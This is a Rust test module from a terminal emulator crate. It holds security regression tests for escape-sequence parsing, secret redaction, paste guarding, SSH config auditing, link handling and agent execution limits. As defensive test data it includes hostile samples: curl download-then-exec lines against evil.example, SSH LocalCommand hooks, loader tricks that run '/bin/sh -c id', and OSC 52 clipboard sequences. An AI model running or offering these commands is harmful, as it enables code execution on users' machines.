//! Proof/depth round 23: hostile/false-ready seams rounds
//! 2-22 left behind, from a fresh four-slice audit of the
//! crate (VT/input/geometry, session/profile/persistence,
//! paste/OSC/link/agent, recording/history/leap23).
//! Seeded tests first, verified failing on the proof-22
//! tree, then fixed fail-closed. Chief-calls are listed in
//! the commit body. Secret-shaped fixtures are built at
//! runtime from parts, never committed as literals.

#[cfg(test)]
mod tests {
    #[test]
    fn proof23_vt_private_intermediate_csi_not_benign() {
        use crate::vt::{sanitize_for_replay, scan, ReplayPolicy, Risk};
        // A private marker or intermediate makes the final
        // byte a different function; ?A is not CUU, ?J is
        // not ED, $m is not SGR. None may read Benign or
        // survive replay sanitising as if plain.
        for seq in [&b"\x1b[?A"[..], b"\x1b[?J", b"\x1b[$m", b"\x1b[?K"] {
            let report = scan(seq);
            assert_eq!(report.sequences.len(), 1, "{seq:?}");
            assert_ne!(
                report.sequences[0].risk(),
                Risk::Benign,
                "{seq:?} classified benign"
            );
        }
        let kept = sanitize_for_replay(b"\x1b[?A", ReplayPolicy::default());
        assert!(kept.is_empty(), "replay kept ?A: {kept:?}");
        // Plain forms stay benign.
        assert_eq!(scan(b"\x1b[A").sequences[0].risk(), Risk::Benign);
        assert_eq!(scan(b"\x1b[31m").sequences[0].risk(), Risk::Benign);
    }

    #[test]
    fn proof23_vt_parse_sgr_colour_desync() {
        use crate::vt::{parse_sgr, scan, SgrAttribute};
        // sgr_state refuses these whole; vt::parse_sgr must
        // not reinterpret the remains as a colour/attribute.
        for seq in [
            &b"\x1b[38;5:9;196m"[..],
            b"\x1b[38;;5m",
            b"\x1b[48;2::1;2;3m",
        ] {
            let report = scan(seq);
            let attrs = parse_sgr(seq, &report.sequences[0]);
            assert!(
                !attrs.iter().any(|a| matches!(
                    a,
                    SgrAttribute::Foreground(_) | SgrAttribute::Background(_) | SgrAttribute::Blink
                )),
                "{seq:?} desynced into {attrs:?}"
            );
        }
        // Well-formed colour still parses.
        let seq = b"\x1b[38;5;196m";
        let attrs = parse_sgr(seq, &scan(seq).sequences[0]);
        assert!(attrs
            .iter()
            .any(|a| matches!(a, SgrAttribute::Foreground(_))));
    }

    #[test]
    fn proof23_damage_cap_merge_not_full_in_disguise() {
        use crate::damage::{DamageConfig, DamageTracker, FramePlan};
        let mut t = DamageTracker::with_config(
            100,
            100,
            DamageConfig {
                max_rects: 1,
                ..Default::default()
            },
        );
        let _ = t.plan_frame(); // consume initial full frame
        t.mark_cell(0, 0);
        t.mark_cell(99, 99);
        // Cap-merging unions the corners into a 100x100
        // rect: that is a full repaint and must say so.
        assert!(
            matches!(t.plan_frame(), FramePlan::Full),
            "merged full repaint reported as rects"
        );
    }

    #[test]
    fn proof23_vt_geometry_printable_run_not_capped_silently() {
        use crate::vt_geometry::VtGeometry;
        let mut g = VtGeometry::new(1024, 1024);
        g.feed(&vec![b'a'; 100_000]);
        // 100_000 printables at 1024 cols advance ~97 rows;
        // capping advances at 4096 loses the rest silently.
        assert!(g.row >= 90, "row {} after 100k printables", g.row);
    }

    #[test]
    fn proof23_grid_from_lines_strips_escapes_whole() {
        use crate::grid_codec::{Cell, Grid};
        // Charset designation ESC ( B is one sequence; the
        // B must not land as a cell.
        let g = Grid::from_lines(&["\x1b(BX"], 10);
        assert_eq!(g.get(0, 0), Some(Cell::new('X', 0)));
        // Double ESC: second ESC starts the real sequence.
        let g = Grid::from_lines(&["\x1b\x1b[31mX"], 10);
        assert_eq!(g.get(0, 0), Some(Cell::new('X', 0)));
        assert_eq!(g.get(1, 0), None.or(g.get(1, 0)).filter(|c| c.ch != '['));
    }

    #[test]
    fn proof23_input_decrqm_out_of_domain_empty() {
        use crate::input::InputModes;
        let modes = InputModes::new();
        // mode_report::reply refuses 0 and >99_999 (proof22);
        // the input.rs twin must agree, not mint wire forms
        // the crate's own parsers refuse.
        assert!(modes.decrqm_response(0).is_empty());
        assert!(modes.decrqm_response(100_000).is_empty());
        assert!(modes.decrqm_response(u32::MAX).is_empty());
        assert!(!modes.decrqm_response(2004).is_empty());
    }

    #[test]
    fn proof23_selection_word_range_exact_boundary() {
        use crate::selection::word_range;
        // MAX_WORD_CHARS is 8192; an 8193-char token centred
        // in the window returned whole, one past the cap.
        assert_eq!(word_range(&"a".repeat(8193), 4096), None);
        assert_eq!(word_range(&"a".repeat(8192), 4096), Some((0, 8191)));
    }

    #[test]
    fn proof23_keyboard_legacy_collides_ctrl_equivalents() {
        use crate::keyboard::{
            encode_modify_other_keys, legacy_collides, KeyMods, ModifyOtherKeys,
        };
        let ctrl = KeyMods {
            ctrl: true,
            ..KeyMods::NONE
        };
        // Ctrl+2=NUL, Ctrl+6=RS, Ctrl+-=US, Ctrl+/=DEL share
        // legacy bytes with named keys, like Ctrl+@/[/_/?
        for c in ['2', '6', '-', '/'] {
            assert!(legacy_collides(c as u32, ctrl), "Ctrl+{c} not colliding");
            assert!(
                encode_modify_other_keys(c as u32, ctrl, ModifyOtherKeys(1)).is_some(),
                "level-1 left Ctrl+{c} legacy"
            );
        }
    }

    #[test]
    fn proof23_regex_class_range_and_double_quantifier() {
        use crate::regex::Regex;
        // [a-\d] is refused; the mirror [\d-z] silently
        // reinterpreted the range as literals.
        assert!(Regex::new(r"[\d-z]", false).is_err());
        assert!(Regex::new(r"[[:alpha:]-z]", false).is_err());
        assert!(Regex::new(r"[\d\-z]", false).is_ok());
        // a** is refused as double quantifier; a{2}{3}
        // silently matched the literal text aa{3}.
        assert!(Regex::new("a{2}{3}", false).is_err());
        assert!(Regex::new("a{2}", false).is_ok());
    }

    #[test]
    fn proof23_input_sync_output_clock_regression() {
        use crate::input::SyncOutput;
        let mut s = SyncOutput::new();
        s.begin(10_000);
        // A regressed clock read as zero elapsed, freezing
        // the frame the timeout exists to unfreeze.
        assert!(!s.should_defer(0), "regressed clock still defers");
        assert!(s.expire(0), "regressed clock never expires");
    }

    #[test]
    fn proof23_env_secret_url_query_quoted_masked() {
        use crate::env_model::EnvSet;
        let tok = ["ghp", "_abcdefghij"].concat();
        let mut env = EnvSet::default();
        env.set("MIRROR_URL", &format!("https://{tok}@example.com/x.git"))
            .unwrap();
        env.set("DOWNLOAD_URL", "https://example.com/dl?api_key=abcdefghij")
            .unwrap();
        env.set("NOTE", &format!("\"{tok}\"")).unwrap();
        let redacted = env.redacted();
        for (name, value) in &redacted {
            assert!(!value.contains(&tok), "{name} leaked token: {value}");
            assert!(
                !value.contains("abcdefghij"),
                "{name} leaked credential: {value}"
            );
        }
        assert_eq!(env.secret_count(), 3);
    }

    #[test]
    fn proof23_mux_preset_main_two_panes_valid() {
        use crate::mux_layout::{
            parse_layout, preset_layout, serialize_layout, validate_tiling, Preset, Rect,
        };
        for preset in [Preset::MainHorizontal, Preset::MainVertical] {
            let tree = preset_layout(preset, &[0, 1], Rect::new(80, 24, 0, 0), 0).unwrap();
            assert!(
                validate_tiling(&tree).is_ok(),
                "{preset:?} two-pane tree fails its own validator"
            );
            let text = serialize_layout(&tree);
            assert!(!text.is_empty());
            assert!(parse_layout(&text).is_ok(), "{preset:?} round-trip");
        }
    }

    #[test]
    fn proof23_macro_validate_set_bindings_past_cap() {
        use crate::keybindings::{Action, Binding, Chord};
        use crate::macro_plan::{parse_definition, validate_set, MacroConflict};
        let plan =
            parse_definition("rebuild on Ctrl+Alt+B: text \"cargo build\"; key Enter").unwrap();
        let mut bindings: Vec<Binding> = (0..1024)
            .map(|_| Binding {
                action: Action::Find,
                chord: Chord::parse("Ctrl+Alt+X").unwrap(),
            })
            .collect();
        bindings.push(Binding {
            action: Action::NewTab,
            chord: Chord::parse("Ctrl+Alt+B").unwrap(),
        });
        let conflicts = validate_set(&[plan], &bindings);
        assert!(
            conflicts
                .iter()
                .any(|c| matches!(c, MacroConflict::ShadowsBinding { .. })),
            "shadow past binding cap validated clean: {conflicts:?}"
        );
    }

    #[test]
    fn proof23_session_forged_scroll_offset_no_overflow() {
        use crate::profiles::ProfileKind;
        use crate::session::TabSession;
        use std::path::Path;
        let mut tab = TabSession::spawn(ProfileKind::Bash, None, Path::new("/tmp"), 80, 24);
        tab.scroll_offset = usize::MAX;
        let mods = platform::Modifiers {
            shift: true,
            ..Default::default()
        };
        assert!(tab.send_key(platform::Key::PageUp, mods));
        assert_eq!(tab.scroll_offset, tab.scrollback_len());
    }

    #[test]
    fn proof23_ime_digits_page_size_bounded_by_labels() {
        use crate::ime_plan::{CandidateList, LabelStyle};
        let items: Vec<String> = (0..26).map(|i| format!("c{i}")).collect();
        // Digits labels cover slots 0-9 only; a 26-wide page
        // strands candidates 10-25 unlabelled/unselectable.
        assert!(CandidateList::validate(items.clone(), 0, 26, LabelStyle::Digits).is_err());
        assert!(CandidateList::validate(items, 0, 10, LabelStyle::Digits).is_ok());
    }

    #[test]
    fn proof23_snippets_roundtrip_last_used_and_description() {
        use crate::snippets::{Snippet, SnippetLibrary};
        let mut lib = SnippetLibrary::new();
        let mut s = Snippet::new("x", "echo hi").unwrap();
        s.description = " hi ".into();
        s.uses = 0;
        s.last_used_ms = 42;
        lib.add(s).unwrap();
        let (back, errors) = SnippetLibrary::from_text(&lib.to_text());
        assert!(errors.is_empty(), "{errors:?}");
        let got = back.get("x").unwrap();
        assert_eq!(got.last_used_ms, 42, "timestamp lost in round-trip");
        assert_eq!(got.description, " hi ", "description rewritten");
    }

    #[test]
    fn proof23_persistence_noncanonical_hex_escapes_refused() {
        use crate::persistence::SessionState;
        // Writer emits \t \n \r; \x09/\x0a/\x0d are alternate
        // spellings of the same bytes (parser differential,
        // proof18 class). The bad tab must be skipped.
        for esc in ["\\x09", "\\x0a", "\\x0d"] {
            let text = format!(
                "crabby-terminal-session 1\nactive 0\ntab\tbash\t/tmp{esc}x\t\ntab\tbash\t/home\t\n"
            );
            let state = SessionState::parse(&text).unwrap();
            assert_eq!(
                state.tabs.len(),
                1,
                "{esc} tab accepted: {:?}",
                state.tabs.len()
            );
        }
    }

    #[test]
    fn proof23_prompt_render_module_error_bounded() {
        use crate::prompt_theme::{render_module, PromptContext, RenderOptions};
        let name = format!("{}\x1b]52;c;AAAA\x07", "x".repeat(100_000));
        let err =
            render_module(&name, &PromptContext::default(), &RenderOptions::default()).unwrap_err();
        assert!(err.len() < 128, "error echoes {} bytes", err.len());
        assert!(
            !err.chars().any(|c| c.is_control()),
            "error carries controls"
        );
    }

    #[test]
    fn proof23_keybindings_comment_flood_examined_cap() {
        use crate::keybindings::parse_overrides;
        let text = "#\n".repeat(100_000) + "find = Ctrl+F\n";
        let (parsed, _) = parse_overrides(&text);
        assert!(
            !parsed.errors.is_empty(),
            "comment flood scanned whole with no truncation note"
        );
    }

    #[test]
    fn proof23_agent_musl_loader_refused() {
        use crate::agent::{AgentApi, AgentPermissions};
        let mut api = AgentApi::empty(AgentPermissions {
            can_execute: true,
            ..Default::default()
        });
        for loader in [
            "ld-musl-x86_64.so.1",
            "ld64.so.1",
            "/lib/ld-musl-aarch64.so.1",
        ] {
            let err = api
                .run_argv(
                    loader,
                    &["/bin/sh".into(), "-c".into(), "id".into()],
                    None,
                    true,
                    0,
                )
                .unwrap_err();
            assert!(
                err.contains("refusing to run"),
                "{loader} not refused as loader: {err}"
            );
        }
    }

    #[test]
    fn proof23_shell_unc_cwd_not_local() {
        use crate::shell_integration::ShellIntegration;
        let mut si = ShellIntegration::new();
        let accepted = si.on_osc("7;file:////evil.example/share", 0, 0);
        assert!(
            !accepted || !si.cwd_is_local(Some("myhost")),
            "UNC cwd adopted as local: {:?}",
            si.cwd
        );
        let mut si = ShellIntegration::new();
        let accepted = si.on_osc("633;P;Cwd=\\\\evil.example\\share", 0, 0);
        assert!(
            !accepted || !si.cwd_is_local(Some("myhost")),
            "backslash UNC cwd adopted as local: {:?}",
            si.cwd
        );
    }

    #[test]
    fn proof23_redact_assignment_spellings() {
        use crate::redact::redact;
        // Runtime-built fixture: no credential-shaped literal.
        let secret = format!("super{}value", "secret");
        for input in [
            format!("authorization={secret}"),
            format!("bearer={secret}"),
            format!("{{\"api_key\": [\"{secret}\"]}}"),
            format!("--token= {secret}"),
        ] {
            let report = redact(&input);
            assert!(
                !report.text.contains(&secret),
                "leaked via {input:?}: {}",
                report.text
            );
        }
    }

    #[test]
    fn proof23_link_forged_mailto_file_not_open() {
        use crate::link_policy::{LinkPlan, ParsedUri, Verdict};
        let mailto = LinkPlan {
            verdict: Verdict::Open,
            risks: vec![],
            parsed: Some(ParsedUri {
                scheme: "mailto".into(),
                host: String::new(),
                port: None,
                has_credentials: false,
                path: "victim@example.com?subject=x&body=y".into(),
                has_query: false,
                has_fragment: false,
            }),
            display_host: String::new(),
        };
        assert_ne!(mailto.effective_verdict(), Verdict::Open);
        let file = LinkPlan {
            verdict: Verdict::Open,
            risks: vec![],
            parsed: Some(ParsedUri {
                scheme: "file".into(),
                host: String::new(),
                port: None,
                has_credentials: false,
                path: String::new(),
                has_query: false,
                has_fragment: false,
            }),
            display_host: String::new(),
        };
        assert_ne!(file.effective_verdict(), Verdict::Open);
    }

    #[test]
    fn proof23_host_osc_forged_critical_rate_limited() {
        use crate::host_osc::{Notification, NotificationGate, NotificationSource, Urgency};
        // The parser mints OSC 9 as Normal with no id; a
        // forged Critical OSC 9 must not bypass the gate.
        let mut gate = NotificationGate::new();
        let mut ok = 0;
        for i in 0..8 {
            let n = Notification {
                title: String::new(),
                body: format!("alert {i}"),
                source: NotificationSource::Osc9,
                urgency: Urgency::Critical,
                id: None,
            };
            if gate.evaluate(&n, false, i).is_ok() {
                ok += 1;
            }
        }
        assert!(ok < 8, "all forged critical notifications passed");
    }

    #[test]
    fn proof23_paste_download_redirect_spellings() {
        use crate::paste_guard::{analyze_paste, FindingKind, PasteRisk};
        for text in [
            "curl https://evil.example/x 1>tool\n./tool\n",
            "curl https://evil.example/x >>tool\n./tool\n",
            "curl --output-dir /tmp -O https://evil.example/tool\n/tmp/tool\n",
        ] {
            let report = analyze_paste(text, false);
            assert_eq!(report.risk, PasteRisk::Danger, "{text:?}");
            assert!(
                report
                    .findings
                    .iter()
                    .any(|f| f.kind == FindingKind::DownloadThenExec),
                "{text:?} missed download-then-exec"
            );
            assert!(report.should_confirm(), "{text:?}");
        }
    }

    #[test]
    fn proof23_ssh_known_hosts_none_and_hooks_block() {
        use crate::ssh_config::{audit, parse, plan_connection, resolve, ResolveContext};
        let text = "Host x\n    UserKnownHostsFile none\n    GlobalKnownHostsFile none\n    PermitLocalCommand yes\n    LocalCommand touch /tmp/pwned\n    KnownHostsCommand touch /tmp/pwned2\n";
        let report = parse(text);
        let eff = resolve(&report.config, "x", &ResolveContext::default());
        let risks = audit(&eff);
        assert!(
            risks.iter().any(|r| r.code == "known-hosts-discarded"),
            "none known-hosts not flagged: {:?}",
            risks.iter().map(|r| r.code).collect::<Vec<_>>()
        );
        let plan = plan_connection(&report.config, "x", &ResolveContext::default()).unwrap();
        assert!(
            plan.blocked.is_some(),
            "local-command hooks do not block the plan"
        );
    }

    #[test]
    fn proof23_bidi_findings_cap_keeps_worst_severity() {
        use crate::bidi_guard::{analyze, Severity};
        let text = format!("{} \u{202e}evil", "\u{200d}".repeat(256));
        let report = analyze(&text);
        assert_eq!(report.overrides, 1);
        assert_eq!(
            report.worst_severity(),
            Some(Severity::High),
            "cap hid the override severity"
        );
    }

    #[test]
    fn proof23_links_www_validation_and_127_downgrade() {
        use crate::links::find_links;
        let links = find_links("www.example.com:99999/x www.example..com 127.evil.com:8080/x");
        let targets: Vec<&str> = links.iter().map(|l| l.target.as_str()).collect();
        assert!(
            !targets.iter().any(|t| t.contains("99999")),
            "invalid port linked: {targets:?}"
        );
        assert!(
            !targets.iter().any(|t| t.contains("example..com")),
            "empty label linked: {targets:?}"
        );
        assert!(
            targets.contains(&"https://127.evil.com:8080/x"),
            "public 127.* downgraded: {targets:?}"
        );
    }

    #[test]
    fn proof23_tmux_control_only_names_refused() {
        use crate::tmux_control::parse_line;
        for line in [
            "%window-renamed @1 \x1b\x1b",
            "%message \x1b\x1b",
            "%session-renamed \x1b\x1b",
        ] {
            assert!(parse_line(line).is_err(), "{line:?} parsed as empty name");
        }
    }

    #[test]
    fn proof23_leap23_bdf_min_dim_no_panic() {
        use crate::leap23::bdf_font::BdfFont;
        let text =
            "STARTCHAR x\nENCODING 88\nDWIDTH -2147483648 0\nBBX 1 1 0 0\nBITMAP\n80\nENDCHAR\n";
        let font = BdfFont::parse(text);
        assert!(font.glyphs.is_empty(), "i32::MIN advance retained");
        assert!(!font.diagnostics.is_empty());
    }

    #[test]
    fn proof23_history_zsh_metafy_byte_not_char() {
        use crate::history_file::{export_plan, HistoryEntry, HistoryFormat};
        // U+00C3 is UTF-8 C3 83; zsh unmetafies raw byte
        // 0x83 on read, corrupting the command. The
        // representability check must be byte-based.
        let entry = HistoryEntry {
            command: "echo \u{c3}x".into(),
            started_at: None,
            elapsed_secs: None,
            paths: Vec::new(),
            truncated: false,
        };
        let plan = export_plan(&[entry], HistoryFormat::ZshPlain);
        assert_eq!(plan.entries, 0, "corrupting command counted representable");
    }

    #[test]
    fn proof23_image_plan_aspect_no_wrap() {
        use crate::graphics::MAX_IMAGE_DIM;
        use crate::image_plan::{plan_image, Dimension, ImageRequest};
        let req = ImageRequest {
            intrinsic_w_px: 1,
            intrinsic_h_px: 8192,
            cell_w_px: 8192,
            viewport_cols: 1024,
            want_width: Dimension::Cells(1024),
            want_height: Dimension::Auto,
            preserve_aspect: true,
            allow_upscale: true,
            encoded_bytes: 1,
            ..Default::default()
        };
        match plan_image(&req) {
            Ok(plan) => {
                assert!(plan.display_h_px >= 1, "zero-height plan");
                assert!(
                    plan.display_w_px <= MAX_IMAGE_DIM,
                    "over-cap width {}",
                    plan.display_w_px
                );
                assert!(plan.display_h_px <= MAX_IMAGE_DIM);
            }
            Err(_) => {}
        }
    }

    #[test]
    fn proof23_analytics_nbsp_bearer_marker() {
        use crate::command_analytics::contains_secret_marker;
        use crate::history_analytics::sanitize_command;
        let cmd = format!("curl -H 'Bearer\u{a0}{}'", "x".repeat(20));
        assert!(contains_secret_marker(&cmd), "NBSP evaded marker scan");
        assert_eq!(sanitize_command(&cmd), "<redacted>");
        let cmd = format!("curl -H 'Basic\u{2003}{}'", "y".repeat(20));
        assert!(contains_secret_marker(&cmd));
        assert_eq!(sanitize_command(&cmd), "<redacted>");
    }

    #[test]
    fn proof23_telnet_environ_no_mid_var_truncate() {
        use crate::leap23::telnet::{environ_is_payload, parse_environ};
        let vars: Vec<(String, String)> = (0..5)
            .map(|i| (format!("V{i}"), "A".repeat(1024)))
            .collect();
        let allow: Vec<&str> = vars.iter().map(|(n, _)| n.as_str()).collect();
        let (payload, dropped) = environ_is_payload(&vars, &allow, false);
        assert!(dropped >= 1, "truncated vars not counted dropped");
        let parsed = parse_environ(&payload).unwrap_or_default();
        for (_, value) in &parsed {
            if let Some(v) = value {
                assert_eq!(v.len(), 1024, "value truncated mid-variable");
            }
        }
    }

    #[test]
    fn proof23_shell_expand_shift_overflow_refused() {
        use crate::leap23::shell_expand::{eval_arithmetic, Env};
        let mut env = Env::new();
        assert!(eval_arithmetic("3 << 62", &mut env, 0).is_err());
        assert!(eval_arithmetic("1 << 63", &mut env, 0).is_err());
        assert_eq!(eval_arithmetic("1 << 62", &mut env, 0).unwrap(), 1i64 << 62);
        assert!(eval_arithmetic("1 ** -1", &mut env, 0).is_err());
        assert!(eval_arithmetic("0 ** -1", &mut env, 0).is_err());
    }

    #[test]
    fn proof23_recording_summarize_signals_truncation() {
        use crate::recording::{summarize, CastEvent, EventKind, MAX_EVENTS};
        let events: Vec<CastEvent> = (0..=MAX_EVENTS)
            .map(|_| CastEvent {
                time_ms: 0,
                kind: EventKind::Output,
                data: "x".into(),
            })
            .collect();
        assert!(
            summarize(&events).truncated,
            "over-cap slice summarised as complete"
        );
    }

    #[test]
    fn proof23_kitty_chunked_declared_size_checked() {
        use crate::graphics::{parse_kitty, KittyAssembler};
        let head = parse_kitty(b"Ga=T,s=1,v=1,S=999,m=1;AAAA").unwrap();
        let cont = parse_kitty(b"Gm=0;AA==").unwrap();
        let mut asm = KittyAssembler::new();
        assert_eq!(asm.feed(head).unwrap(), None);
        assert!(
            asm.feed(cont).is_err(),
            "declared S=999 vs assembled 4 bytes accepted"
        );
    }

    #[test]
    fn proof23_ls_colors_canonical_sgr_only() {
        use crate::leap23::ls_colors::{valid_sgr, Indicator, LsColors};
        // "+31" parses as u32 in Rust but ESC[+31m is not
        // SGR ('+' is an intermediate byte).
        assert!(!valid_sgr("+31"));
        assert_eq!(
            LsColors::parse("di=+31").indicator(Indicator::Directory),
            None
        );
        let c = LsColors::parse("di=34");
        let out = c.escape("31m\x1b]52;c;?\x07");
        assert!(
            !out.contains("]52"),
            "escape passed hostile text raw: {out:?}"
        );
        assert_eq!(c.escape("31"), "\x1b[31m");
    }

    #[test]
    fn proof23_inputrc_negated_unknown_condition_inactive() {
        use crate::leap23::inputrc::{parse, Context};
        let rc = parse(
            "$if !bogus=x\n\"\\C-a\": abort\n$endif\n",
            &Context::default(),
        );
        assert!(
            rc.bindings.is_empty(),
            "negated unknown condition activated its branch"
        );
    }

    #[test]
    fn proof23_a11y_speak_char_no_raw_controls() {
        use crate::a11y_buffer::ReviewBuffer;
        let buf = ReviewBuffer::new(vec!["hi".into()], 0);
        for c in ['\x1b', '\u{202e}', '\u{200d}', '\x07'] {
            let spoken = buf.speak_char(c);
            assert!(
                !spoken.contains(c),
                "speak_char returned {c:?} raw: {spoken:?}"
            );
        }
    }
}
